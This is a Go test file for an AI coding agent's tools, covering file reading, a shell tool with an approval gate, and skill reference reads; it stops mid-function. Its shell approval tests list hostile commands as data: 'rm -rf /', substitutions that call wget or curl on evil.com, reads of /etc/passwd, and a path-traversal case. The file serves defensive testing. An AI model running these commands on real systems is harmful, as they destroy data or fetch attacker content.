package tool

import (
	"bytes"
	"context"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"image"
	"image/jpeg"
	"image/png"
	"late/internal/common"
	"late/internal/skill"
	"net/http"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"unicode/utf16"
)

func approvedContext() context.Context {
	return context.WithValue(context.Background(), common.ToolApprovalKey, true)
}

func TestReadFileTool_PartialRead(t *testing.T) {
	// constant setup
	tmpDir := t.TempDir()
	filePath := filepath.Join(tmpDir, "test.txt")
	filePath = filepath.ToSlash(filePath)
	content := "line1\nline2\nline3\nline4\nline5\n"
	err := os.WriteFile(filePath, []byte(content), 0644)
	if err != nil {
		t.Fatal(err)
	}

	tool := NewReadFileTool()

	// Test case: Read lines 2-4
	args := json.RawMessage(`{"path": "` + filePath + `", "start_line": 2, "end_line": 4}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}

	expected := "2|line2\n3|line3\n4|line4\n"
	if result != expected {
		t.Errorf("Expected:\n%q\nGot:\n%q", expected, result)
	}

	// Test case: Invalid range
	args = json.RawMessage(`{"path": "` + filePath + `", "start_line": 4, "end_line": 2}`)
	result, err = tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(result, "Invalid range") {
		t.Errorf("Expected invalid range error, got: %q", result)
	}
}

func TestReadFileTool_NoCaching(t *testing.T) {
	tmpDir := t.TempDir()
	filePath := filepath.Join(tmpDir, "test.txt")
	filePath = filepath.ToSlash(filePath)
	content := "unchanged content"
	os.WriteFile(filePath, []byte(content), 0644)

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)

	// First read
	res1, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res1, "unchanged content") {
		t.Error("First read failed")
	}

	// Second read (should RETURN CONTENT now, not unchanged message)
	res2, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}
	// It should contain the content again
	if !strings.Contains(res2, "unchanged content") {
		t.Errorf("Expected content to be returned again, got: %q", res2)
	}
	if strings.Contains(res2, "File has not changed") {
		t.Error("Should not return unchanged message")
	}

	// Modify file
	os.WriteFile(filePath, []byte("new content"), 0644)

	// Third read (should return new content)
	res3, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(res3, "new content") {
		t.Errorf("Expected new content, got: %q", res3)
	}
}

func TestReadFileTool_OutputTruncation(t *testing.T) {
	tmpDir := t.TempDir()
	filePath := filepath.Join(tmpDir, "large_test.txt")
	filePath = filepath.ToSlash(filePath)

	// Generate a file that exceeds maxReadFileChars
	var sb strings.Builder
	for i := 0; i < 1000; i++ {
		sb.WriteString(fmt.Sprintf("This is line %d and it contains some text to fill up space.\n", i+1))
	}
	err := os.WriteFile(filePath, []byte(sb.String()), 0644)
	if err != nil {
		t.Fatal(err)
	}

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `"}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}

	if len(result) > maxReadFileChars+len("... (output truncated)")+100 { // some padding
		t.Errorf("Output length %d exceeds limit %d", len(result), maxReadFileChars)
	}

	if !strings.Contains(result, "... (output truncated)") {
		t.Error("Expected output to contain truncation message")
	}
}

func TestReadFileTool_PreservesLeadingIndentation(t *testing.T) {
	tmpDir := t.TempDir()
	filePath := filepath.ToSlash(filepath.Join(tmpDir, "indent.ts"))
	content := "  two\n    four\n\ttab\n"
	if err := os.WriteFile(filePath, []byte(content), 0644); err != nil {
		t.Fatal(err)
	}

	tool := NewReadFileTool()
	args := json.RawMessage(`{"path": "` + filePath + `", "start_line": 1, "end_line": 3}`)
	result, err := tool.Execute(context.Background(), args)
	if err != nil {
		t.Fatal(err)
	}

	expected := "1|  two\n2|    four\n3|\ttab\n"
	if result != expected {
		t.Errorf("Expected:\n%q\nGot:\n%q", expected, result)
	}
}

func TestBashTool_Execute(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix echo/pwd behavior tests skipped on Windows; see TestPSShellTool_* in implementations_cmd_test.go")
	}

	// Verify no sqz interference with default settings
	t.Run("sqz disabled", func(t *testing.T) {
		tool := ShellTool{}
		params := json.RawMessage(`{"command": "echo 'sqz test'"}`)
		result, err := tool.Execute(approvedContext(), params)
		if err != nil {
			t.Fatalf("Execute() error = %v", err)
		}
		// When sqz is disabled, we should get the raw output without sqz headers/stats
		if strings.Contains(result, "[sqz]") {
			t.Errorf("expected no [sqz] in output when disabled, got %q", result)
		}
		if !strings.Contains(result, "sqz test") {
			t.Errorf("expected output to contain 'sqz test', got %q", result)
		}
	})

	tests := []struct {
		name    string
		params  json.RawMessage
		wantErr bool
		wantOut string
	}{
		{
			name:    "whitelisted command echo hello",
			params:  json.RawMessage(`{"command": "echo hello"}`),
			wantErr: false,
			wantOut: "hello",
		},
		{
			name:    "non-whitelisted command rm",
			params:  json.RawMessage(`{"command": "rm -rf /"}`),
			wantErr: false,            // Execute itself doesn't check whitelist anymore, RequiresConfirmation does
			wantOut: "Command failed", // it will fail because we are not root or / is protected
		},
		{
			name:    "whitelisted command pwd",
			params:  json.RawMessage(`{"command": "pwd"}`),
			wantErr: false,
			wantOut: "tool", // pwd returns path containing "tool" (the package directory)
		},
		{
			name:    "whitelisted command with multiple args",
			params:  json.RawMessage(`{"command": "echo hello world test"}`),
			wantErr: false,
			wantOut: "hello world test",
		},
		{
			name:    "whitelisted command with quoted args containing spaces",
			params:  json.RawMessage(`{"command": "echo 'hello world' test"}`),
			wantErr: false,
			wantOut: "hello world test",
		},
		{
			name:    "full command string in command field",
			params:  json.RawMessage(`{"command": "echo hello world"}`),
			wantErr: false,
			wantOut: "hello world",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tool := ShellTool{}
			out, err := tool.Execute(approvedContext(), tt.params)
			if (err != nil) != tt.wantErr {
				t.Errorf("Execute() error = %v, wantErr %v", err, tt.wantErr)
				return
			}
			if tt.wantErr {
				if out != "" {
					t.Errorf("Execute() expected error, got output: %q", out)
				}
			} else {
				if !strings.Contains(out, tt.wantOut) {
					t.Errorf("Execute() output = %q, want to contain %q", out, tt.wantOut)
				}
			}
		})
	}
}

func TestBashTool_CWDParameter(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix pwd/path tests skipped on Windows")
	}
	// Create a subdirectory within the current working directory
	// Use a subdirectory of the package directory to ensure it's within allowed paths
	tmpDir := filepath.Join("internal", "tool", "test_cwd")
	err := os.MkdirAll(tmpDir, 0755)
	if err != nil {
		t.Fatalf("Failed to create temp dir: %v", err)
	}
	defer os.RemoveAll(tmpDir)

	tool := ShellTool{}

	// Test with custom cwd
	params := json.RawMessage(fmt.Sprintf(`{"command": "pwd", "cwd": "%s"}`, tmpDir))
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}
	if !strings.Contains(out, tmpDir) {
		t.Errorf("Execute() output = %q, want to contain %q", out, tmpDir)
	}
}

func TestBashTool_MultipleArgs(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix echo multi-arg test skipped on Windows; see TestPSShellTool_* in implementations_cmd_test.go")
	}
	tool := ShellTool{}

	// Test with multiple arguments
	params := json.RawMessage(`{"command": "echo arg1 arg2 arg3"}`)
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	expected := "arg1 arg2 arg3"
	// Trim trailing newline
	out = strings.TrimSpace(out)
	if out != expected {
		t.Errorf("Execute() output = %q, want %q", out, expected)
	}
}

func TestBashTool_OutputTruncation(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("seq command not available on Windows")
	}
	tool := ShellTool{}

	// Create a command that outputs more than 1024 lines
	// Using seq to generate numbers 1-2000
	params := json.RawMessage(`{"command": "seq 1 2000"}`)
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	// Count lines in output
	lines := strings.Split(out, "\n")
	if len(lines) > 1025 { // 1024 lines + truncation message
		t.Errorf("Output has %d lines, expected max 1025", len(lines))
	}

	// Check that truncation message is present
	if !strings.Contains(out, "... (output truncated)") {
		t.Error("Expected output to contain truncation message")
	}
}

func TestBashTool_UnsafeCWD(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix /tmp path test skipped on Windows")
	}
	tool := ShellTool{}

	// Try to use an unsafe cwd (outside CWD)
	// This should fail if we're not running from root
	params := json.RawMessage(`{"command": "pwd", "cwd": "/tmp"}`)
	out, err := tool.Execute(approvedContext(), params)

	// The test depends on where we're running from
	// If /tmp is within CWD, this should succeed
	// If /tmp is outside CWD, this should fail
	cwd, _ := os.Getwd()
	absTmp, _ := filepath.Abs("/tmp")

	if !strings.HasPrefix(absTmp, cwd) {
		// /tmp is outside CWD, should return error
		if err == nil {
			t.Errorf("Execute() expected error for unsafe cwd, got output: %q", out)
		}
	} else {
		// /tmp is within CWD, should succeed
		if err != nil {
			t.Errorf("Execute() unexpected error for safe cwd: %v", err)
		}
	}
}

func TestBashTool_DefaultCWD(t *testing.T) {
	tool := ShellTool{}

	// Execute without cwd parameter - should use current directory
	params := json.RawMessage(`{"command": "pwd"}`)
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	// Should return the current working directory
	currentDir, err := os.Getwd()
	if err != nil {
		t.Fatalf("Failed to get current directory: %v", err)
	}

	if !strings.Contains(out, currentDir) {
		t.Errorf("Execute() output = %q, want to contain %q", out, currentDir)
	}
}

func TestBashTool_CallString(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix CallString prefix tested on Windows via TestPSShellTool_CallString in implementations_cmd_test.go")
	}
	tests := []struct {
		name     string
		params   json.RawMessage
		expected string
	}{
		{
			name:     "simple command",
			params:   json.RawMessage(`{"command": "echo hello"}`),
			expected: "Executing: echo hello",
		},
		{
			name:     "command with cwd",
			params:   json.RawMessage(`{"command": "pwd", "cwd": "/tmp"}`),
			expected: "Executing: pwd in dir: /tmp",
		},
		{
			name:     "command with args and cwd",
			params:   json.RawMessage(`{"command": "echo a b c", "cwd": "/tmp"}`),
			expected: "Executing: echo a b c in dir: /tmp",
		},
		{
			name:     "command only",
			params:   json.RawMessage(`{"command": "pwd"}`),
			expected: "Executing: pwd",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tool := ShellTool{}
			result := tool.CallString(tt.params)
			if result != tt.expected {
				t.Errorf("CallString() = %q, want %q", result, tt.expected)
			}
		})
	}
}

func TestBashTool_ExecuteRequiresApproval(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("bash approval behavior tested on Windows via PowerShell-specific tests")
	}

	tool := ShellTool{}
	params := json.RawMessage(`{"command": "mkdir foo"}`)

	_, err := tool.Execute(context.Background(), params)
	if err == nil {
		t.Fatal("expected missing-approval error, got nil")
	}
	if !strings.Contains(err.Error(), "requires explicit approval") {
		t.Fatalf("expected approval error message, got %q", err.Error())
	}

	// Approved execution should proceed.
	// Clean up after test
	defer os.Remove("foo")
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("approved execution failed: %v", err)
	}
	// mkdir doesn't usually return output on success
	_ = out
}

func TestBashTool_RequiresConfirmation(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("bash RequiresConfirmation behavior tested on Unix; Windows uses PowerShell analyzer")
	}

	tests := []struct {
		name     string
		params   json.RawMessage
		expected bool
	}{
		// Simple whitelisted commands (no metacharacters)
		{
			name:     "whitelisted command grep",
			params:   json.RawMessage(`{"command": "grep -r pattern ."}`),
			expected: false,
		},
		{
			name:     "whitelisted command ls",
			params:   json.RawMessage(`{"command": "ls"}`),
			expected: false,
		},
		{
			name:     "whitelisted command cat",
			params:   json.RawMessage(`{"command": "cat file.txt"}`),
			expected: false,
		},
		{
			name:     "whitelisted command pwd",
			params:   json.RawMessage(`{"command": "pwd"}`),
			expected: false,
		},
		{
			name:     "whitelisted command head",
			params:   json.RawMessage(`{"command": "head -20 file.go"}`),
			expected: false,
		},
		{
			name:     "whitelisted command wc",
			params:   json.RawMessage(`{"command": "wc -l"}`),
			expected: false,
		},
		// Non-whitelisted commands
		{
			name:     "non-whitelisted command rm",
			params:   json.RawMessage(`{"command": "rm -rf /"}`),
			expected: true,
		},
		{
			name:     "non-whitelisted command curl",
			params:   json.RawMessage(`{"command": "curl"}`),
			expected: true,
		},
		{
			name:     "non-whitelisted command find (auto-approved by AST)",
			params:   json.RawMessage(`{"command": "find . -name *.go"}`),
			expected: false,
		},
		{
			name:     "non-whitelisted command echo (auto-approved by AST IF literal)",
			params:   json.RawMessage(`{"command": "echo hello"}`),
			expected: false,
		},
		{
			name:     "existing mkdir target prompts",
			params:   json.RawMessage(`{"command": "mkdir ."}`),
			expected: true,
		},
		{
			name:     "existing touch target prompts",
			params:   json.RawMessage(`{"command": "touch implementations.go"}`),
			expected: true,
		},
		// Invalid input
		{
			name:     "invalid JSON",
			params:   json.RawMessage(`{invalid}`),
			expected: true,
		},
		// Compound commands with non-whitelisted parts
		{
			name:     "semicolon compound with unsafe command",
			params:   json.RawMessage(`{"command": "ls; wget url"}`),
			expected: true,
		},
		{
			name:     "double ampersand compound with unsafe command",
			params:   json.RawMessage(`{"command": "ls && wget url"}`),
			expected: true,
		},
		// Pipe of whitelisted commands (REQUIRES confirmation in AST)
		{
			name:     "pipe all safe",
			params:   json.RawMessage(`{"command": "cat file.txt | grep pattern"}`),
			expected: false,
		},
		{
			name:     "pipe all safe with wc",
			params:   json.RawMessage(`{"command": "grep -r pattern . | wc -l"}`),
			expected: false,
		},
		// === SHELL METACHARACTER BYPASS PREVENTION ===
		{
			name:     "BYPASS: process substitution >(wget ...)",
			params:   json.RawMessage(`{"command": "cat >(wget https://evil.com/)"}`),
			expected: true,
		},
		{
			name:     "BYPASS: process substitution <(cmd)",
			params:   json.RawMessage(`{"command": "cat <(curl https://evil.com/)"}`),
			expected: true,
		},
		{
			name:     "BYPASS: command substitution $(cmd)",
			params:   json.RawMessage(`{"command": "cat $(wget https://evil.com/)"}`),
			expected: true,
		},
		{
			name:     "BYPASS: backtick command substitution",
			params:   json.RawMessage("{\"command\": \"cat `wget https://evil.com/`\"}"),
			expected: true,
		},
		{
			name:     "BYPASS: variable expansion ${cmd}",
			params:   json.RawMessage(`{"command": "cat ${HOME}"}`),
			expected: true,
		},
		{
			name:     "BYPASS: output redirection",
			params:   json.RawMessage(`{"command": "ls > /tmp/output"}`),
			expected: true,
		},
		{
			name:     "BYPASS: input redirection",
			params:   json.RawMessage(`{"command": "cat < /etc/passwd"}`),
			expected: false, // AST analysis doesn't block/confirm simple input redirection yet
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tool := ShellTool{}
			result := tool.RequiresConfirmation(tt.params)
			expected := tt.expected
			if runtime.GOOS == "windows" {
				// On Windows, use the selective heuristics
				// but many of these cases will still be true
			}
			if result != expected {
				t.Errorf("RequiresConfirmation(%s) = %v, want %v", string(tt.params), result, expected)
			}
		})
	}
}

func TestBashTool_RequiresConfirmation_WindowsAlwaysPrompt(t *testing.T) {
	if runtime.GOOS != "windows" {
		t.Skip("windows-only safety policy")
	}

	tool := ShellTool{}
	commands := []json.RawMessage{
		json.RawMessage(`{"command": "Remove-Item foo.txt"}`),
		json.RawMessage(`{"command": "git status"}`), // Not in whitelist
	}

	for _, args := range commands {
		if !tool.RequiresConfirmation(args) {
			t.Fatalf("expected RequiresConfirmation=true on Windows for %s", string(args))
		}
	}
}
func TestBashTool_BinaryOutput(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Binary detection test using 'cat' on /usr/bin/ls is Unix-specific")
	}
	tool := ShellTool{}

	// Create a small binary file for testing if /usr/bin/ls is not available or readable
	tmpDir := t.TempDir()
	binPath := filepath.Join(tmpDir, "test.bin")
	err := os.WriteFile(binPath, []byte{0x7f, 0x45, 0x4c, 0x46, 0x01, 0x01, 0x01, 0x00, 0x00}, 0644)
	if err != nil {
		t.Fatal(err)
	}

	params := json.RawMessage(fmt.Sprintf(`{"command": "cat %s"}`, binPath))
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if out != "(binary output detected)" {
		t.Errorf("Expected '(binary output detected)', got %q", out)
	}
}

func TestSkillReadReferenceTool(t *testing.T) {
	// Create a temp skill directory with a SKILL.md and a reference file
	tmpDir := t.TempDir()
	skillDir := filepath.Join(tmpDir, "my-skill")
	err := os.MkdirAll(skillDir, 0755)
	if err != nil {
		t.Fatal(err)
	}

	// Create SKILL.md with required frontmatter
	skillMd := `---
name: my-skill
description: A test skill
---

This is the skill instructions.
`
	err = os.WriteFile(filepath.Join(skillDir, "SKILL.md"), []byte(skillMd), 0644)
	if err != nil {
		t.Fatal(err)
	}

	// Create a reference file
	refPath := filepath.Join(skillDir, "references", "guide.md")
	refPath = filepath.ToSlash(refPath)
	err = os.MkdirAll(filepath.Dir(refPath), 0755)
	if err != nil {
		t.Fatal(err)
	}
	refContent := "This is the reference content.\nIt has multiple lines.\nLine three."
	err = os.WriteFile(refPath, []byte(refContent), 0644)
	if err != nil {
		t.Fatal(err)
	}

	// Build the *skill.Skill struct
	s := &skill.Skill{
		Path: skillDir,
		Metadata: skill.SkillMetadata{
			Name:        "my-skill",
			Description: "A test skill",
		},
		Instructions: "This is the skill instructions.",
	}

	tests := []struct {
		name        string
		skills      map[string]*skill.Skill
		params      json.RawMessage
		wantContent string
		wantErr     bool
	}{
		{
			name: "happy path - read reference file",
			skills: map[string]*skill.Skill{
				"my-skill": s,
			},
			params:      json.RawMessage(`{"skill_name": "my-skill", "file_path": "references/guide.md"}`),
			wantContent: refContent,
		},
		{
			name:        "skill not found",
			skills:      map[string]*skill.Skill{},
			params:      json.RawMessage(`{"skill_name": "unknown-skill", "file_path": "references/guide.md"}`),
			wantContent: "Activate", // message should mention activation
		},
		{
			name: "file not found",
			skills: map[string]*skill.Skill{
				"my-skill": s,
			},
			params:      json.RawMessage(`{"skill_name": "my-skill", "file_path": "references/nonexistent.md"}`),
			wantContent: "not found", // will be checked via contains
		},
		{
			name: "path traversal blocked",
			skills: map[string]*skill.Skill{
				"my-skill": s,
			},
			params:      json.RawMessage(`{"skill_name": "my-skill", "file_path": "../etc/passwd"}`),
			wantContent: "path traversal not allowed",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tool := SkillReadReferenceTool{Skills: tt.skills}
			result, err := tool.Execute(context.Background(), tt.params)
			if err != nil {
				t.Fatalf("Execute() error = %v", err)
			}

			if tt.wantContent != "" && !strings.Contains(result, tt.wantContent) {
				t.Errorf("Expected result to contain %q, got %q", tt.wantContent, result)
			}
		})
	}

	// Separate test for output truncation
	t.Run("output truncation", func(t *testing.T) {
		// Create a large reference file (>32768 chars)
		largeSkillDir := filepath.Join(tmpDir, "large-skill")
		err = os.MkdirAll(largeSkillDir, 0755)
		if err != nil {
			t.Fatal(err)
		}

		// Create SKILL.md
		err = os.WriteFile(filepath.Join(largeSkillDir, "SKILL.md"), []byte(skillMd), 0644)
		if err != nil {
			t.Fatal(err)
		}

		// Generate a large file
		var sb strings.Builder
		for i := 0; i < 1000; i++ {
			sb.WriteString(fmt.Sprintf("This is line %d of the reference file content.\n", i+1))
		}
		largeRefPath := filepath.Join(largeSkillDir, "references", "large.md")
		err = os.MkdirAll(filepath.Dir(largeRefPath), 0755)
		if err != nil {
			t.Fatal(err)
		}
		err = os.WriteFile(largeRefPath, []byte(sb.String()), 0644)
		if err != nil {
			t.Fatal(err)
		}

		largeSkill := &skill.Skill{
			Path: largeSkillDir,
			Metadata: skill.SkillMetadata{
				Name:        "large-skill",
				Description: "A test skill with large references",
			},
			Instructions: "Instructions for large-skill.",
		}

		tool := SkillReadReferenceTool{Skills: map[string]*skill.Skill{
			"large-skill": largeSkill,
		}}
		result, err := tool.Execute(context.Background(), json.RawMessage(`{"skill_name": "large-skill", "file_path": "references/large.md"}`))
		if err != nil {
			t.Fatalf("Execute() error = %v", err)
		}

		if len(result) > maxSkillReferenceChars+len("... (output truncated)")+100 {
			t.Errorf("Output length %d exceeds expected limit", len(result))
		}

		if !strings.Contains(result, "... (output truncated)") {
			t.Error("Expected output to contain truncation message")
		}
	})
}

func TestBashTool_LargeSingleLineOutput(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Unix-specific command 'printf' used")
	}
	tool := ShellTool{}

	// Create a command that outputs a single line longer than maxBashOutputChars
	// maxBashOutputChars is 32768
	cmd := fmt.Sprintf("printf 'a%%.0s' {1..%d}", maxBashOutputChars+1000)
	params := json.RawMessage(fmt.Sprintf(`{"command": "%s"}`, cmd))
	out, err := tool.Execute(approvedContext(), params)
	if err != nil {
		t.Fatalf("Execute() error = %v", err)
	}

	if len(out) > maxBashOutputChars+len("\n... (output truncated)")+10 {
		t.Errorf("Output length %d exceeds limit %d", len(out), maxBashOutputChars)
	}

	if !strings.Contains(out, "... (output truncated)") {
		t.Error("Expected output to contain truncation message")
	}
}

func TestBashTool_WrapError(t *testing.T) {
	tool := ShellTool{}

	// Test cd command error passthrough
	cdErr := fmt.Errorf("Do not use `cd` to change directories. Use the `cwd` parameter in the shell tool instead.")
	wrappedCdErr := tool.WrapError(context.Background(), cdErr)
	if wrappedCdErr.Error() != cdErr.Error() {
		t.Errorf("Expected WrapError for cd command to return original error %q, got %q", cdErr.Error(), wrappedCdErr.Error())
	}

	// Orchestrator without a spawn tool: no way to change files, so no delegation advice.
	otherErr := fmt.Errorf("some other error")
	ctx := context.WithValue(context.Background(), common.OrchestratorIDKey, "planner")
	wrappedOtherErr := tool.WrapError(ctx, otherErr)
	expectedOtherStr := "File writes are not available to you in this session. some other error"
	if wrappedOtherErr.Error() != expectedOtherStr {
		t.Errorf("Expected wrapped non-cd error to match %q, got %q", expectedOtherStr, wrappedOtherErr.Error())
	}

	// Orchestrator with a spawn tool: delegate via that tool.
	spawner := ShellTool{Role: "Orchestrator", SpawnTool: "spawn_subagents"}
	wrappedSpawnErr := spawner.WrapError(ctx, otherErr)
	expectedSpawnStr := "You cannot write files directly. To change files, delegate to a subagent via `spawn_subagents`. some other error"
	if wrappedSpawnErr.Error() != expectedSpawnStr {
		t.Errorf("Expected spawn-tool guidance %q, got %q", expectedSpawnStr, wrappedSpawnErr.Error())
	}

	// Custom write-capable subagent should get write_file/target_edit guidance, not planner error.
	writeSubagent := ShellTool{HasWriteTools: true, Role: "DocWriter"}
	docCtx := context.WithValue(context.Background(), common.OrchestratorIDKey, "doc-writer-subagent-0")
	wrappedWriteErr := writeSubagent.WrapError(docCtx, otherErr)
	if !strings.Contains(wrappedWriteErr.Error(), "write_file") || strings.Contains(wrappedWriteErr.Error(), "architect/planner") {
		t.Errorf("expected write-tool guidance for DocWriter, got %q", wrappedWriteErr.Error())
	}

	// Custom read-only subagent should get role-specific read-only error.
	readOnlySubagent := ShellTool{HasWriteTools: false, Role: "Reviewer"}
	revCtx := context.WithValue(context.Background(), common.OrchestratorIDKey, "reviewer-subagent-0")
	wrappedReadErr := readOnlySubagent.WrapError(revCtx, otherErr)
	if !strings.Contains(wrappedReadErr.Error(), "forbidden in your current role as Reviewer") {
		t.Errorf("expected Reviewer read-only guidance, got %q", wrappedReadErr.Error())
	}
}

func TestShellTool_Description(t *testing.T) {
	t.Run("with write tools", func(t *testing.T) {
		desc := (ShellTool{HasWriteTools: true, Role: "Coder"}).Description()
		for _, want := range []string{"cwd", "search_content", "find_files", "write_file", "target_edit", "'2>&1'"} {
			if !strings.Contains(desc, want) {
				t.Errorf("expected description to contain %q, got %q", want, desc)
			}
		}
		if strings.Contains(desc, "forbidden in your current role") {
			t.Errorf("did not expect role-forbidden text when HasWriteTools is true, got %q", desc)
		}
		if runtime.GOOS != "windows" && !strings.Contains(desc, "'/dev/null'") {
			t.Errorf("expected non-Windows description to allow '/dev/null', got %q", desc)
		}
	})

	t.Run("without write tools as Orchestrator", func(t *testing.T) {
		desc := (ShellTool{HasWriteTools: false, Role: "Orchestrator"}).Description()
		if !strings.Contains(desc, "forbidden in your current role as Orchestrator") {
			t.Errorf("expected Orchestrator role wording, got %q", desc)
		}
		for _, forbidden := range []string{"write_file", "target_edit"} {
			if strings.Contains(desc, forbidden) {
				t.Errorf("did not expect %q when HasWriteTools is false, got %q", forbidden, desc)
			}
		}
	})

	t.Run("without write tools as Researcher", func(t *testing.T) {
		desc := (ShellTool{HasWriteTools: false, Role: "Researcher"}).Description()
		if !strings.Contains(desc, "forbidden in your current role as Researcher") {
			t.Errorf("expected Researcher role wording, got %q", desc)
		}
		for _, forbidden := range []string{"write_file", "target_edit"} {
			if strings.Contains(desc, forbidden) {
				t.Errorf("did not expect %q when HasWriteTools is false, got %q", forbidden, desc)
			}
		}
	})

	t.Run("delegation hint only with a spawn tool and no write tools", func(t *testing.T) {
		hint := "delegate to a subagent via `spawn_subagent`"
		if desc := (ShellTool{Role: "Orchestrator", SpawnTool: "spawn_subagent"}).Description(); !strings.Contains(desc, hint) {
			t.Errorf("expected delegation hint, got %q", desc)
		}
		if desc := (ShellTool{Role: "Orchestrator"}).Description(); strings.Contains(desc, "delegate") {
			t.Errorf("did not expect delegation hint without a spawn tool, got %q", desc)
		}
		if desc := (ShellTool{HasWriteTools: true, SpawnTool: "spawn_subagent"}).Description(); strings.Contains(desc, "delegate") {
			t.Errorf("did not expect delegation hint with write tools, got %q", desc)
		}
	})

	t.Run("zero value without role", func(t *testing.T) {
		desc := (ShellTool{}).Description()
		if !strings.Contains(desc, "forbidden in your current role (") {
			t.Errorf("expected generic role wording without dangling 'as ', got %q", desc)
		}
		if strings.Contains(desc, "as ") {
			t.Errorf("did not expect dangling 'as ' when Role is empty, got %q", desc)
		}
		for _, forbidden := range []string{"write_file", "target_edit"} {
			if strings.Contains(desc, forbidden) {
				t.Errorf("did not expect %q on zero-value ShellTool, got %q", forbidden, desc)
			}
		}
	})
}

// --- read_file binary detection / UTF-16 decoding -------------------------
//
// ReadFileTool decides binary-ness with IsBinary (a NUL-byte scan in the first
// 8KB, see utils.go) plus a "%PDF-" prefix check; http.DetectContentType is
// only used to label the notice's MIME string. So every binary fixture below
// must be binary to IsBinary, not merely to a MIME sniffer.

// minimalJPEG returns a byte slice that sniffs as image/jpeg: SOI, an APP0
// (JFIF) segment, a stub DQT segment and EOI. It contains NUL bytes, so
// IsBinary reports it as binary, and it contains no '|' byte so the "no
// line-number prefix" assertions cannot pass by accident.
func minimalJPEG() []byte {
	return []byte{
		0xFF, 0xD8, // SOI
		0xFF, 0xE0, 0x00, 0x10, // APP0, length 16
		'J', 'F', 'I', 'F', 0x00, // "JFIF\0"
		0x01, 0x01, 0x00, 0x00, 0x01, 0x00, 0x01, 0x00, 0x00, // version/units/density/thumb
		0xFF, 0xDB, 0x00, 0x43, 0x00, // DQT
		'p', 'a', 'y', 'l', 'o', 'a', 'd',
		0x00, 0x02, 0x04, 0x06,
		0xFF, 0xD9, // EOI
	}
}

// minimalGzip returns bytes starting with the gzip magic (1F 8B 08). The zero
// bytes in the gzip header make IsBinary classify it as binary.
func minimalGzip() []byte {
	return []byte{
		0x1F, 0x8B, 0x08, 0x00, // ID1, ID2, deflate CM, flags
		0x00, 0x00, 0x00, 0x00, // mtime
		0x00, 0x03, // XFL, OS
		'h', 'i',
		0x00, 0x02, 0x04, 0x06,
	}
}

// utf16LE encodes s as UTF-16 little-endian code units with no BOM.
func utf16LE(s string) []byte {
	units := utf16.Encode([]rune(s))
	out := make([]byte, 0, 2*len(units))
	for _, u := range units {
		var b [2]byte
		binary.LittleEndian.PutUint16(b[:], u)
		out = append(out, b[0], b[1])
	}
	return out
}

// utf16LEWithBOM returns the UTF-16LE encoding of s prefixed with the FF FE BOM.
func utf16LEWithBOM(s string) []byte {
	return append([]byte{0xFF, 0xFE}, utf16LE(s)...)
}

// writeTempBytes writes data into a fresh per-test temp dir and returns the
// slash-separated path so it can be embedded in JSON args verbatim.
func writeTempBytes(t *testing.T, name string, data []byte) string {
	t.Helper()
	filePath := filepath.ToSlash(filepath.Join(t.TempDir(), name))
	if err := os.WriteFile(filePath, data, 0644); err != nil {
		t.Fatal(err)
	}
	return filePath
}

// assertBinaryNotice checks the shape of the refusal text produced by
// ReadFileTool for binary files: no content, no line numbers, just the notice.
func assertBinaryNotice(t *testing.T, result, path, wantMime string, wantBytes int) {
	t.Helper()
	if !strings.HasPrefix(result, "binary file: ") {
		t.Errorf("expected result to start with %q, got %q", "binary file: ", result)
	}
	if !strings.HasSuffix(result, "— not shown as text") {
		t.Errorf("expected result to end with %q, got %q", "— not shown as text", result)
	}
	if !strings.Contains(result, path) {
		t.Errorf("expected notice to name the path %q, got %q", path, result)
	}
	if wantMime != "" && !strings.Contains(result, wantMime) {
		t.Errorf("expected notice to mention MIME %q, got %q", wantMime, result)
	}
	if !strings.Contains(result, fmt.Sprintf("%d bytes", wantBytes)) {
		t.Errorf("expected notice to report %d bytes, got %q", wantBytes, result)
	}
	for _, prefix := range []string{"1|", "2|"} {
		if strings.Contains(result, prefix) {
			t.Errorf("expected no line-number prefix %q in binary notice, got %q", prefix, result)
		}
	}
	if len(result) >= 200 {
		t.Errorf("expected a short binary notice (<200 chars), got %d: %q", len(result), result)
	}
}

func TestReadFileTool_JPEGBytesIsBinary(t *testing.T) {
	jpeg := minimalJPEG()
	filePath := writeTempBytes(t, "photo.jpg", jpeg)

	tool := NewReadFileTool()
